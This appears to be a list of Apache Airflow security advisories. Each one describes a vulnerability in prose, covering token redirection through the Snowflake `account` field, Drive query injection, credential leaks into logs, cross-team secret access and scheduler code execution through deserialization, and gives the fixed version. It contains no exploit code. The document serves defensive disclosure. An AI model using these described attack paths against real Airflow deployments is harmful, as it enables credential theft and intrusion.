CVE-2026-81930 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-81930) [\[CVE json\]](./CVE-2026-81930.cve.json) [\[OSV json\]](./CVE-2026-81930.osv.json)



_Last updated: 2026-09-29T08:57:17.400Z_

### Affected

* Apache Airflow Snowflake provider before 6.18.0


### Description

Apache Airflow&#x27;s Snowflake provider did not validate the connection&#x27;s `account` and `region` fields before interpolating them into request URLs. The SQL API endpoint is built as `https://{account}.snowflakecomputing.com/api/v2/statements`, so an `account` value containing `/`, `?` or `#` demotes the intended domain to a path, query or fragment and leaves the attacker in control of the request host.<br><br>The provider sends that request with an `Authorization: Bearer` header carrying a JWT minted from the connection&#x27;s private key, or the configured OAuth or programmatic access token. A user who can edit the Snowflake connection but cannot read its secrets — Airflow gives connection-configuration users write-only access to stored credentials, and a `private_key_file` lives on the worker rather than in the connection — can therefore cause a valid token for the account to be delivered to a host of their choosing and replay it against the genuine Snowflake endpoint. No Dag-authoring ability is required: the attacker edits the connection and waits for an existing Dag to use it. The same unvalidated value was also used to build the OAuth token-request URL and the Cortex Agent base URL.<br><br>Affects deployments where Snowflake connections are editable by users who are not trusted with the connection&#x27;s credentials. Users are advised to upgrade to `apache-airflow-providers-snowflake` `6.18.0` or later, which rejects `account` and `region` values containing anything other than letters, digits, `.`, `_` and `-` in every URL the provider builds from them.

### References
* https://github.com/apache/airflow/pull/72174
* https://lists.apache.org/thread/324jm2mxd5x4nq85jfw1ostz94xwzrmk


### Credits
* Claude Security Scans (tool)
* Jarek Potiuk (remediation developer)


## Google Drive query injection via unescaped file and folder names ## { #CVE-2026-81914 }

CVE-2026-81914 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-81914) [\[CVE json\]](./CVE-2026-81914.cve.json) [\[OSV json\]](./CVE-2026-81914.osv.json)



_Last updated: 2026-09-29T08:57:15.653Z_

### Affected

* Apache Airflow Google provider before 22.6.0


### Description

Apache Airflow&#x27;s Google provider built Google Drive search expressions by interpolating file and folder names directly into single-quoted string literals, without escaping the quote character that delimits them. A name containing an apostrophe therefore terminated the literal early and appended clauses of the attacker&#x27;s choosing to the query.<br><br>The names are frequently not written by the Dag author. In a wildcard `gcs_to_gdrive` transfer they come from the source bucket listing, so anyone able to create objects in that bucket controls them — typically an external data producer or an ingest-only service account, a different trust principal from the Dag author. An injected clause can broaden the match and so steer which file or folder the hook resolves: an upload can be directed into a folder the attacker named, and, because downloads select the most recently modified match, a download can return a file they placed rather than the one the Dag asked for.<br><br>Affects deployments passing externally-sourced names to the Google Drive hook, including wildcard `gcs_to_gdrive` transfers from buckets writable by less-trusted principals. Users are advised to upgrade to `apache-airflow-providers-google` `22.6.0` or later, which escapes quote and backslash characters in every value interpolated into a Drive query.

### References
* https://github.com/apache/airflow/pull/72166
* https://lists.apache.org/thread/90osv795jrqds051y7v3lcdzhsospooo


### Credits
* Claude Security Scans (tool)
* Jarek Potiuk (remediation developer)


## Teradata transfer operators embed cloud storage credentials in SQL text, task logs and Teradata query logs ## { #CVE-2026-81862 }

CVE-2026-81862 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-81862) [\[CVE json\]](./CVE-2026-81862.cve.json) [\[OSV json\]](./CVE-2026-81862.osv.json)



_Last updated: 2026-09-29T08:57:13.929Z_

### Affected

* Apache Airflow Teradata provider before 3.7.0


### Description

Apache Airflow&#x27;s Teradata provider embedded cloud storage credentials directly into SQL statements. `S3ToTeradataOperator` and `AzureBlobStorageToTeradataOperator` interpolate the source bucket&#x27;s credentials as plain string literals into the `CREATE MULTISET TABLE ... LOCATION` statement whenever the bucket is private and no `teradata_authorization_name` is configured — which is the default credential path for both operators. The statement is then logged and executed, so the credentials reach two places outside the operator&#x27;s control.<br><br>The two operators expose different credentials through different channels, and deployments should check both. `S3ToTeradataOperator` takes its values from `s3_hook.get_credentials()`, which under an instance profile or IRSA returns runtime AWS credentials that were never registered with Airflow&#x27;s secrets masker — and the STS session token is runtime-generated and therefore unmasked even when an AWS connection is configured. Those credentials appear **in the Airflow task log**, readable by any user with log-view permission on the Dag. `AzureBlobStorageToTeradataOperator` takes its storage account key from the connection, so the masker usually redacts the task-log copy; its exposure is the Teradata side. **Both** operators write the credentials into Teradata&#x27;s DBQL query logs and live monitoring views, where Airflow&#x27;s masking never applies and the values persist for that system&#x27;s log retention period.<br><br>Affects deployments using either operator against a private bucket or container without a Teradata `AUTHORIZATION` object. Users are advised to upgrade to `apache-airflow-providers-teradata` `3.7.0` or later, which keeps the credential-bearing statement out of the Airflow task log. Upgrading does not remove the credentials from Teradata&#x27;s query logs and monitoring views, which Airflow cannot redact: users should configure `teradata_authorization_name` with a Teradata `AUTHORIZATION` object so that credentials are never inlined, and should rotate any credentials previously used through the inline path.

### References
* https://github.com/apache/airflow/pull/72176
* https://lists.apache.org/thread/0vfpoh6l8gz0dpbc9z50dmkc3z07o83l


### Credits
* Claude Security Scans (tool)
* Jarek Potiuk (remediation developer)


## Any realm client's credentials mint an Airflow session JWT ## { #CVE-2026-76187 }

CVE-2026-76187 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-76187) [\[CVE json\]](./CVE-2026-76187.cve.json) [\[OSV json\]](./CVE-2026-76187.osv.json)



_Last updated: 2026-09-16T14:44:25.736Z_

### Affected

* Apache Airflow Keycloak provider before 0.10.0


### Description

Apache Airflow Keycloak provider: the unauthenticated token endpoint accepts a client-credentials grant for any confidential client registered in the Keycloak realm, not only the client configured for Airflow. No allowlist restricts which client ids may authenticate, so the credentials of an unrelated application that happens to share the realm are valid Airflow login credentials, and Airflow mints a signed session token for that application&#x27;s service account. The endpoint also answers unauthenticated credential guesses against Keycloak under Airflow&#x27;s identity.<br><br>Affects deployments using the Keycloak auth manager whose realm is shared with other confidential clients. The attacker needs valid credentials for any one of those clients, not for Airflow. Resource authorization is still evaluated per subject, so the access gained is whatever that service account holds, plus any endpoint gated only on being authenticated.<br><br>Users of apache-airflow-providers-keycloak are recommended to upgrade to version 0.10.0 or later, which accepts only the configured client on that grant.

### References
* https://github.com/apache/airflow/pull/72205
* https://lists.apache.org/thread/j1b9ddljxphqvoc41z7gthj4zh34vmlw?users@airflow.apache.org
* https://lists.apache.org/thread/5cqh5ojl3718ogb0q1dcd9vdr47z7gp3


### Credits
* Claude Security Scans (tool)
* Jarek Potiuk (remediation developer)


## Keycloak token cookies not bound to Airflow session identity ## { #CVE-2026-76186 }

CVE-2026-76186 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-76186) [\[CVE json\]](./CVE-2026-76186.cve.json) [\[OSV json\]](./CVE-2026-76186.osv.json)



_Last updated: 2026-09-16T14:44:19.051Z_

### Affected

* Apache Airflow Keycloak provider before 0.10.0


### Description

Apache Airflow Keycloak provider: from Airflow 3.3 the Keycloak auth manager takes a user&#x27;s identity from the signed Airflow session token but takes the Keycloak access and refresh tokens used for every authorization decision from separate, unauthenticated cookies, and never checks that the two describe the same subject. A user who holds any valid Airflow login of their own, together with another subject&#x27;s Keycloak access or refresh token obtained out of band, can pair the two: Airflow then authorizes requests with the foreign token&#x27;s privileges while the session identity, audit log and cache keys continue to name the attacker&#x27;s own account. The refresh path re-issues an Airflow session token for the original identity carrying the foreign tokens, so the mismatched pairing survives across sessions.<br><br>Affects deployments running Airflow 3.3 or later with the Keycloak auth manager. Earlier versions carried the Keycloak tokens inside the signed session token, so the binding existed and was lost when they moved into separate cookies.<br><br>Users of apache-airflow-providers-keycloak are recommended to upgrade to version 0.10.0 or later, which binds the cookie-supplied tokens to the session identity.

### References
* https://github.com/apache/airflow/pull/72207
* https://lists.apache.org/thread/5cqh5ojl3718ogb0q1dcd9vdr47z7gp3?users@airflow.apache.org
* https://lists.apache.org/thread/5cqh5ojl3718ogb0q1dcd9vdr47z7gp3


### Credits
* Claude Security Scans (tool)
* Jarek Potiuk (remediation developer)


## SecretCache: non-injective team cache key enables cross-team secret disclosure in multi-team mode ## { #CVE-2026-76185 }

CVE-2026-76185 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-76185) [\[CVE json\]](./CVE-2026-76185.cve.json) [\[OSV json\]](./CVE-2026-76185.osv.json)



_Last updated: 2026-11-17T15:11:11.644Z_

### Affected

* Apache Airflow Task SDK from 1.2.0 before 1.4.0


### Description

Apache Airflow's Task SDK secret cache built its keys from the team name and secret id with unescaped `_` delimiters, so different (team, secret id) pairs could collide. In multi-team deployments a Dag author could read another team's Variable or Connection value by crafting a colliding secret id. Only deployments with both `core.multi_team = True` and `secrets.use_cache = True` are affected.<br><br>Users are advised to upgrade to apache-airflow 3.4.0 or later. Deployments that cannot upgrade can set `secrets.use_cache = False`.

### References
* https://github.com/apache/airflow/pull/72201
* https://lists.apache.org/thread.html/6rqgrbqyvry6gn7g3rtrfk35gbrq6d50


### Credits
* Nurmuhammad Davronbekov (finder)
* Jarek Potiuk (remediation developer)


## Assets events API returns asset events for every Dag with no per-Dag authorization filter ## { #CVE-2026-75158 }

CVE-2026-75158 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-75158) [\[CVE json\]](./CVE-2026-75158.cve.json) [\[OSV json\]](./CVE-2026-75158.osv.json)



_Last updated: 2026-11-03T04:29:15.186Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.3.2


### Description

Apache Airflow's `/assets/events` API returned asset events for every Dag in the deployment, with no filter restricting them to the Dags the caller is authorized to read. Any authenticated user holding asset-read access could therefore enumerate asset events — including the source Dag ID, task ID, run ID and event timestamps — for Dags they have no permission to see. Because the filter was also absent from the count query, `total_entries` and pagination disclosed the existence of hidden Dags even without inspecting individual rows. Deployments are affected whenever per-Dag access control is used to separate teams or tenants; no special configuration is required. Upgrade to apache-airflow 3.3.2 or later.

### References
* https://github.com/apache/airflow/pull/71741
* https://lists.apache.org/thread/rx5lg86l0qkjl2s7dtmpqxjq0xplr4fy


### Credits
* n0mi1k (finder)
* Jarek Potiuk (remediation developer)


## Asset queued-events DELETE endpoints gated on Dag READ instead of Dag EDIT (asset-triggered scheduling suppression) ## { #CVE-2026-75157 }

CVE-2026-75157 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-75157) [\[CVE json\]](./CVE-2026-75157.cve.json) [\[OSV json\]](./CVE-2026-75157.osv.json)



_Last updated: 2026-11-03T04:29:14.057Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.3.2


### Description

Apache Airflow's asset queued-events DELETE endpoints checked the caller's Dag-axis permission with `READ` instead of `EDIT`. Any authenticated user who could read a Dag could therefore delete that Dag's queued asset events, silently suppressing asset-triggered scheduling for it — a state-changing action gated on a read-only permission. Deployments are affected whenever asset-triggered scheduling is in use and Dag read access is granted more widely than Dag edit access, which is the normal RBAC arrangement; no special configuration is required. Upgrade to apache-airflow 3.3.2 or later.

### References
* https://github.com/apache/airflow/pull/71736
* https://lists.apache.org/thread/f2ngj296z48b3x14ss3pgbs41lbnlgmp


### Credits
* n0mi1k (finder)
* Jarek Potiuk (remediation developer)


## FAB Azure AD OAuth: id_token issuer/audience not validated — cross-tenant authentication bypass ## { #CVE-2026-75156 }

CVE-2026-75156 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-75156) [\[CVE json\]](./CVE-2026-75156.cve.json) [\[OSV json\]](./CVE-2026-75156.osv.json)



_Last updated: 2026-09-16T14:46:22.794Z_

### Affected

* Apache Airflow FAB provider from 3.7.3 before 3.8.1


### Description

Apache Airflow FAB provider versions 3.7.3 through 3.8.0 do not validate the issuer or audience of Azure AD `id_token`s during OAuth login. Deployments are affected only when the FAB auth manager is configured with Azure AD as an OAuth provider. Because the signing keys are fetched from Microsoft&#x27;s **multi-tenant** JWKS endpoint, an `id_token` minted in *any* Azure tenant — including one the attacker creates — passes signature verification, and the username and role assignments are then read from that attacker-controlled token. Anyone able to register an Azure tenant can therefore authenticate to the Airflow UI with no prior access to the deployment.<br><br>The fix for **CVE-2026-59243** was incomplete, and this advisory closes the remaining gap: that fix made the provider verify the `id_token` signature, but did not add issuer or audience checks. Operators who already applied the CVE-2026-59243 fix are **still affected and must upgrade again** — 3.7.3 is the release that shipped that fix, so every version containing it falls inside this affected range. Upgrade to apache-airflow-providers-fab `3.8.1` or later.

### References
* https://github.com/apache/airflow/pull/71735
* https://lists.apache.org/thread/n3l6z4jfdxj4p0t8l7m6olkq6xsc6f76
* https://www.cve.org/CVERecord?id=CVE-2026-59243


### Credits
* Roberto Nunes (finder)
* NEO AI Engineer (@neo-ai-engineer, ProjectDiscovery) (tool)
* Jarek Potiuk (remediation developer)


## CeleryExecutor: forged callback workloads run on Celery workers without workload-token validation ## { #CVE-2026-68982 }

CVE-2026-68982 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-68982) [\[CVE json\]](./CVE-2026-68982.cve.json) [\[OSV json\]](./CVE-2026-68982.osv.json)



_Last updated: 2026-11-17T15:11:09.195Z_

### Affected

* Apache Airflow before 3.4.0


### Description

Apache Airflow's CeleryExecutor ran callback workloads (`ExecuteCallback`, used for deadline-alert callbacks) without validating the workload's authentication token. Anyone able to write to the Celery broker could enqueue a forged callback and execute arbitrary code on every CeleryExecutor worker, without Airflow credentials. Deployments using the CeleryExecutor are affected.<br><br>Users are advised to upgrade to apache-airflow 3.4.0 or later, in which the worker claims the callback through the Execution API, validating the token, before running it.

### References
* https://github.com/apache/airflow/pull/71192
* https://www.cve.org/CVERecord?id=CVE-2020-11981
* https://lists.apache.org/thread.html/7t514l87nhjworv2ns22b8ltxr1f7rhg


### Credits
* Or Sahar (Reflectiz) (finder)
* Sean Ghaeli (remediation developer)


## Cross-team authorization bypass in the asset materialization and dag-run result endpoints ## { #CVE-2026-68971 }

CVE-2026-68971 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-68971) [\[CVE json\]](./CVE-2026-68971.cve.json) [\[OSV json\]](./CVE-2026-68971.osv.json)



_Last updated: 2026-11-03T04:29:12.942Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.3.1


### Description

Apache Airflow&#x27;s asset materialization endpoint (`POST /api/v2/assets/{asset_id}/materialize`) and the XCom result check on `wait_dag_run_until_finished` authorized the target Dag without its team, unlike every other authorization site. A team-aware auth manager distinguishes a team-scoped Dag from a global one by that field -- the Keycloak auth manager, for example, checks the `DAG` resource instead of `DAG:&lt;team&gt;` -- so the team-scoped permission that should gate the request was never consulted. In a deployment running multi-team mode with a team-aware auth manager, an authenticated user in one team could trigger Dag runs belonging to another team, supplying their own `dag_run_id` and `conf`, and could read another team&#x27;s XCom values. Deployments using the FAB auth manager are unaffected, as it has no multi-team support. Users are advised to upgrade to apache-airflow 3.3.1 or later, which resolves the Dag&#x27;s team at both sites.

### References
* https://github.com/apache/airflow/pull/70893
* https://lists.apache.org/thread/kfxqqwgojdjdnt6bxg3ord4y41y334fo


### Credits
* @haoxucu (finder)
* Jarek Potiuk (remediation developer)


## Values of a list-shaped Variable are not masked in task logs and the Rendered Templates UI ## { #CVE-2026-68970 }

CVE-2026-68970 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-68970) [\[CVE json\]](./CVE-2026-68970.cve.json) [\[OSV json\]](./CVE-2026-68970.osv.json)



_Last updated: 2026-11-03T04:29:11.784Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.3.1


### Description

Apache Airflow&#x27;s Task SDK did not mask the contents of a Variable whose JSON value is a list, so secrets stored in that shape appeared in cleartext in task logs and in the Rendered Templates UI. Masking was applied only when the deserialized value was a string or a dict; a list at the top level matched neither and was returned unmasked. Any authenticated user able to read the logs or rendered templates of a task that references such a Variable could recover the values, with no special configuration required. This is the list-shaped counterpart of CVE-2026-59244, whose fix covered the dict case only, so deployments that upgraded in response to that advisory remain affected and must upgrade again. Users are advised to upgrade to apache-airflow 3.3.1 or later.

### References
* https://github.com/apache/airflow/pull/70891
* https://lists.apache.org/thread/kkrlnbsk47oght4h38mcd3h2kcb8dt28
* https://www.cve.org/CVERecord?id=CVE-2026-59244


### Credits
* Raphael Zanarelli (@zanarellidev) (finder)
* Jarek Potiuk (remediation developer)


## Bulk Variable and Connection endpoints record secret values in the audit log in cleartext ## { #CVE-2026-68969 }

CVE-2026-68969 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-68969) [\[CVE json\]](./CVE-2026-68969.cve.json) [\[OSV json\]](./CVE-2026-68969.osv.json)



_Last updated: 2026-11-03T04:29:10.688Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.3.1


### Description

Apache Airflow wrote Variable values and Connection `extra` contents to the audit log in cleartext when they were submitted through the bulk endpoints (`PATCH /api/v2/variables` and `PATCH /api/v2/connections`). The audit-log masking recognised only top-level request fields, and a bulk request nests its entities two levels below, so no masking was applied to them. Any authenticated user with audit-log read access -- who need not hold Variables or Connections read at all -- could recover those secrets verbatim, and the Connection `extra` copy is stored unencrypted in the log while the connection table encrypts it. The Airflow UI&#x27;s *Import Variables* action posts to this endpoint, so an ordinary operator import wrote every secret in the file to the log. This is a different code path from CVE-2026-50204: that fix shipped in 3.3.0 and covers the single-entity endpoints only, so deployments that upgraded in response to that advisory remain affected and must upgrade again. Users are advised to upgrade to apache-airflow 3.3.1 or later.

### References
* https://github.com/apache/airflow/pull/70890
* https://lists.apache.org/thread/p3jr90jgp2brto4vwcrx680f3x11y70c
* https://www.cve.org/CVERecord?id=CVE-2026-50204


### Credits
* Harish Kolla (@Har1sh-k) (finder)
* Jarek Potiuk (remediation developer)


## Authorization bypass in the Backfill API through conflicting interpretations of the backfill id ## { #CVE-2026-68968 }

CVE-2026-68968 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-68968) [\[CVE json\]](./CVE-2026-68968.cve.json) [\[OSV json\]](./CVE-2026-68968.osv.json)



_Last updated: 2026-11-03T04:29:09.584Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.3.1


### Description

Apache Airflow&#x27;s Backfill API authorized a request against a Dag id supplied by the caller whenever the `backfill_id` path segment failed to parse. The authorization dependency parsed it with `int()` while the route handler parsed it as pydantic&#x27;s `NonNegativeInt`, which accepts values `int()` rejects (`1.0` coerces to `1`); FastAPI resolves dependencies before endpoint validation, so the two acted on different Dags. An authenticated user holding edit permission on any single Dag could therefore read, pause and cancel backfills belonging to any other Dag, including moving another Dag&#x27;s queued runs to `failed`. No non-default configuration is required and backfill ids are sequential, so finding a target is trivial. Users are advised to upgrade to apache-airflow 3.3.1 or later, which parses the backfill id with the same type the routes declare.

### References
* https://github.com/apache/airflow/pull/70889
* https://lists.apache.org/thread/f9zmw6xs5b4syhwzbl6fsxm4kf2632ol


### Credits
* Harish Kolla (@Har1sh-k) (finder)
* Jarek Potiuk (remediation developer)


## amazon SSM / Secrets Manager backends: team-scope guard bypass resolves another team's Connection or Variable ## { #CVE-2026-68872 }

CVE-2026-68872 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-68872) [\[CVE json\]](./CVE-2026-68872.cve.json) [\[OSV json\]](./CVE-2026-68872.osv.json)



_Last updated: 2026-09-16T14:46:13.734Z_

### Affected

* Apache Airflow Amazon provider before 9.34.0


### Description

The AWS Systems Manager Parameter Store and Secrets Manager backends in Apache Airflow&#x27;s Amazon provider resolved a team-scoped Connection or Variable id through the team-agnostic lookup when the team-scoped lookup missed. In a deployment running multi-team mode with either backend, a caller in one team could resolve a secret belonging to another team by supplying an id that spells out that team&#x27;s namespace, obtaining its credentials in full. No unusual configuration is required beyond enabling multi-team mode and using one of these backends. Users are advised to upgrade to apache-airflow-providers-amazon 9.34.0 or later, which refuses the team-agnostic fall-through for an id that could name a team namespace.

### References
* https://github.com/apache/airflow/pull/70878
* https://lists.apache.org/thread/9nd31g40rd2zpgwwymskvjpfq1xnmllg


### Credits
* Apache Airflow security team (finder)
* Jarek Potiuk (remediation developer)


## yandex Lockbox backend: team-scope guard bypass resolves another team's Connection or Variable ## { #CVE-2026-68871 }

CVE-2026-68871 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-68871) [\[CVE json\]](./CVE-2026-68871.cve.json) [\[OSV json\]](./CVE-2026-68871.osv.json)



_Last updated: 2026-09-16T14:46:11.681Z_

### Affected

* Apache Airflow Yandex provider before 4.5.1


### Description

The Yandex Lockbox secrets backend in Apache Airflow&#x27;s Yandex provider resolved a team-scoped Connection or Variable id through the team-agnostic lookup when the team-scoped lookup missed. In a deployment running multi-team mode with this backend, a caller in one team could resolve a secret belonging to another team by supplying an id that spells out that team&#x27;s namespace, obtaining its credentials in full. No unusual configuration is required beyond enabling multi-team mode and using this backend. Users are advised to upgrade to apache-airflow-providers-yandex 4.5.1 or later, which refuses the team-agnostic fall-through for an id that could name a team namespace.

### References
* https://github.com/apache/airflow/pull/70877
* https://lists.apache.org/thread/jlj9tv085txk4t0j029mvh43mz89o63c


### Credits
* Apache Airflow security team (finder)
* Jarek Potiuk (remediation developer)


## microsoft.azure Key Vault backend: team-scope guard bypass resolves another team's Connection or Variable ## { #CVE-2026-68870 }

CVE-2026-68870 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-68870) [\[CVE json\]](./CVE-2026-68870.cve.json) [\[OSV json\]](./CVE-2026-68870.osv.json)



_Last updated: 2026-09-16T14:46:09.502Z_

### Affected

* Apache Airflow Microsoft Azure provider before 14.1.0


### Description

The Azure Key Vault secrets backend in Apache Airflow&#x27;s Microsoft Azure provider resolved a team-scoped Connection or Variable id through the team-agnostic lookup when the team-scoped lookup missed. In a deployment running multi-team mode with this backend, a caller in one team could resolve a secret belonging to another team by supplying an id that spells out that team&#x27;s namespace, obtaining its credentials in full. No unusual configuration is required beyond enabling multi-team mode and using this backend. Users are advised to upgrade to apache-airflow-providers-microsoft-azure 14.1.0 or later, which refuses the team-agnostic fall-through for an id that could name a team namespace.

### References
* https://github.com/apache/airflow/pull/70876
* https://github.com/apache/airflow/pull/70899
* https://lists.apache.org/thread/dtkk6vtfoj1y4zjyd6s3mzg0v5g9yg0p


### Credits
* Apache Airflow security team (finder)
* Jarek Potiuk (remediation developer)


## google Secret Manager backend: team scope is never applied, exposing every team's Connections and Variables ## { #CVE-2026-68868 }

CVE-2026-68868 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-68868) [\[CVE json\]](./CVE-2026-68868.cve.json) [\[OSV json\]](./CVE-2026-68868.osv.json)



_Last updated: 2026-09-16T14:46:15.844Z_

### Affected

* Apache Airflow Google provider before 22.3.0


### Description

The Google Cloud Secret Manager secrets backend in Apache Airflow&#x27;s Google provider never applied the team scope when resolving Connections and Variables: the caller&#x27;s `team_name` was accepted by the backend but dropped at the internal call boundary, so every lookup resolved against the team-agnostic secret name. In a deployment running multi-team mode with this backend, a task or Dag belonging to one team resolved another team&#x27;s Connection or Variable, obtaining its credentials in full. No unusual configuration is required beyond enabling multi-team mode and using this backend. Users are advised to upgrade to apache-airflow-providers-google 22.3.0 or later, which builds and applies the team-scoped secret name.

### References
* https://github.com/apache/airflow/pull/70869
* https://lists.apache.org/thread/03h5y0fmqlh0yf055zlocxh591ozx69x


### Credits
* Apache Airflow security team (finder)
* Jarek Potiuk (remediation developer)


## Connections test API: team-scope guard bypass resolves another team's environment Connection ## { #CVE-2026-68076 }

CVE-2026-68076 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-68076) [\[CVE json\]](./CVE-2026-68076.cve.json) [\[OSV json\]](./CVE-2026-68076.osv.json)



_Last updated: 2026-11-03T04:29:08.471Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.3.1


### Description

Apache Airflow&#x27;s environment-variable secrets backend resolved a team-scoped Connection or Variable from the wrong team&#x27;s scope. The guard meant to prevent this only ran when no team scope was supplied, and its pattern could not match a team name containing an underscore, which team names are allowed to contain. When the guard did not apply, the lookup fell through to an unconditional global read that resolved the stored `AIRFLOW_CONN__&lt;TEAM&gt;___&lt;ID&gt;` variable regardless of which team asked. In multi-team mode an authenticated user of one team could therefore have `POST /api/v2/connections/test` resolve another team&#x27;s Connection and authenticate outward with that team&#x27;s credentials; the endpoint uses the credentials rather than returning them. Exploitation requires `[core] multi_team` enabled, `[core] test_connection` set to `Enabled` (it ships `Disabled`), team-scoped secrets provisioned as environment variables in the API-server process, and knowledge of the encoded identifier. Redirecting the test at an attacker-controlled host is separately blocked. Users are advised to upgrade to apache-airflow 3.3.1 or later.

### References
* https://github.com/apache/airflow/pull/70736
* https://github.com/apache/airflow/pull/70886
* https://github.com/apache/airflow/pull/70902
* https://lists.apache.org/thread/v4mc51dgmrc1t82mhzsngsgzo2gxsf2l


### Credits
* Andrew Rukin (Arenadata) (finder)
* Jarek Potiuk (remediation developer)


## DAG-author remote code execution on the Scheduler via a Serde `Callback` deserialization gadget ## { #CVE-2026-67587 }

CVE-2026-67587 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-67587) [\[CVE json\]](./CVE-2026-67587.cve.json) [\[OSV json\]](./CVE-2026-67587.osv.json)



_Last updated: 2026-11-03T04:29:07.365Z_

### Affected

* Apache Airflow from 3.3.0 before 3.3.1


### Description

Apache Airflow&#x27;s Task SDK rebuilt a `Callback` object from serialized data by re-running its constructor, which imports the module named by the stored callback path. Because `SyncCallback` is itself an Airflow class it passes the default `allowed_deserialization_classes` allow-list, so tightening that setting does not help. A Dag author — who controls a task instance&#x27;s `next_kwargs` through the task execution API — can therefore cause an arbitrary module to be imported inside the scheduler process, when the scheduler&#x27;s `awaiting_input` timeout sweep deserializes that value. No non-default configuration is required; the sweep runs unconditionally. Versions before 3.3.0 are not affected: the class existed, but the scheduler sweep that reaches it did not. This is a separate code path from CVE-2026-58076 and CVE-2026-67260, which cover different gadgets reaching deserialization — applying either of those fixes does not address this one. Users are advised to upgrade to apache-airflow 3.3.1 or later.

### References
* https://github.com/apache/airflow/pull/70704
* https://lists.apache.org/thread/o00ww4n69qojvsckb464dtwd2nhzy6t0
* https://www.cve.org/CVERecord?id=CVE-2026-58076
* https://www.cve.org/CVERecord?id=CVE-2026-67260


### Credits
* Nguyen Van Hiep (@hypnguyen1209), MBBank (finder)
* Jarek Potiuk (remediation developer)


## DAG-author remote code execution on the Scheduler via awaiting_input next_kwargs deserialization ## { #CVE-2026-67260 }

CVE-2026-67260 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-67260) [\[CVE json\]](./CVE-2026-67260.cve.json) [\[OSV json\]](./CVE-2026-67260.osv.json)



_Last updated: 2026-11-03T04:29:06.241Z_

### Affected

* Apache Airflow from 3.3.0 before 3.3.1


### Description

Apache Airflow 3.3.0 moved human-in-the-loop tasks from the triggerer to a new `awaiting_input` task state swept by the scheduler. That sweep deserializes the task instance&#x27;s `next_kwargs` without an allow-list, so a Dag author — who controls that value through the task execution API — can cause an arbitrary module import and object instantiation inside the scheduler process, or terminate the scheduler job. No non-default configuration is required: the sweep runs unconditionally every 15 seconds, and the default `allowed_deserialization_classes` setting does not cover this code path. Versions before 3.3.0 are not affected, because human-in-the-loop tasks deferred onto the triggerer instead. This is a different code path from CVE-2026-58076, which covers the same unguarded exception-node deserialization reached elsewhere — deployments that applied that fix must upgrade for this issue as well. Users are advised to upgrade to apache-airflow 3.3.1 or later.

### References
* https://github.com/apache/airflow/pull/70685
* https://lists.apache.org/thread/vygr0fh82cjzjp5k4vtfmboxryvm3lyn
* https://www.cve.org/CVERecord?id=CVE-2026-58076


### Credits
* Erik Villegas (GitHub: @erik-451) (finder)
* Jarek Potiuk (remediation developer)


## Config API: team-scoped Celery broker secret disclosed to a Viewer (multi-team masking bypass) ## { #CVE-2026-65017 }

CVE-2026-65017 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-65017) [\[CVE json\]](./CVE-2026-65017.cve.json) [\[OSV json\]](./CVE-2026-65017.osv.json)



_Last updated: 2026-11-03T04:29:05.100Z_

### Affected

* Apache Airflow from 3.3.0 before 3.3.1


### Description

Apache Airflow&#x27;s Config API did not mask team-scoped sensitive configuration values in multi-team deployments. When an administrator has enabled multi-team mode and exposed the Config API, an authenticated Viewer holding only configuration-read access — with no prior access to the secret — could read a team-scoped Celery broker URL, including its embedded credentials, in cleartext, while the equivalent global option was correctly masked. The secrets masker matched only base section and option names and did not normalize team-prefixed sections before the sensitivity check (CWE-200). This is a distinct masker bypass from CVE-2026-48828 and CVE-2026-48892: deployments that upgraded to apache-airflow 3.3.0 to address those issues remain affected by this team-scoped variant. Users are advised to upgrade to apache-airflow 3.3.1 or later, which normalizes team-scoped sections before masking.

### References
* https://github.com/apache/airflow/pull/70755
* https://lists.apache.org/thread/kykn94kjf0tntx4wywtvjowh5bzdgf38
* https://www.cve.org/CVERecord?id=CVE-2026-48828
* https://www.cve.org/CVERecord?id=CVE-2026-48892


### Credits
* Andrew Rukin (Arenadata) (finder)
* Jarek Potiuk (remediation developer)


## FAB auth manager: a DAG named "DAGs" hijacks the global all-DAGs permission (access_control privilege escalation via resource_name() collision) ## { #CVE-2026-59245 }

CVE-2026-59245 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-59245) [\[CVE json\]](./CVE-2026-59245.cve.json) [\[OSV json\]](./CVE-2026-59245.osv.json)



_Last updated: 2026-09-16T14:45:59.383Z_

### Affected

* Apache Airflow FAB provider before 3.7.2


### Description

In the Apache Airflow FAB auth manager, a DAG whose `dag_id` is `DAGs` collided with the global all-DAGs permission resource name produced by `resource_name()`, so a user granted per-DAG `access_control` on that one DAG was silently granted the global all-DAGs permission (privilege escalation). The escalation triggers when a DAG named `DAGs` exists and a lower-privileged user is given per-DAG access to it, granting that user read/edit access to every DAG. Users are advised to upgrade to `apache-airflow-providers-fab` 3.7.2 or later, which disambiguates the resource-name collision.

### References
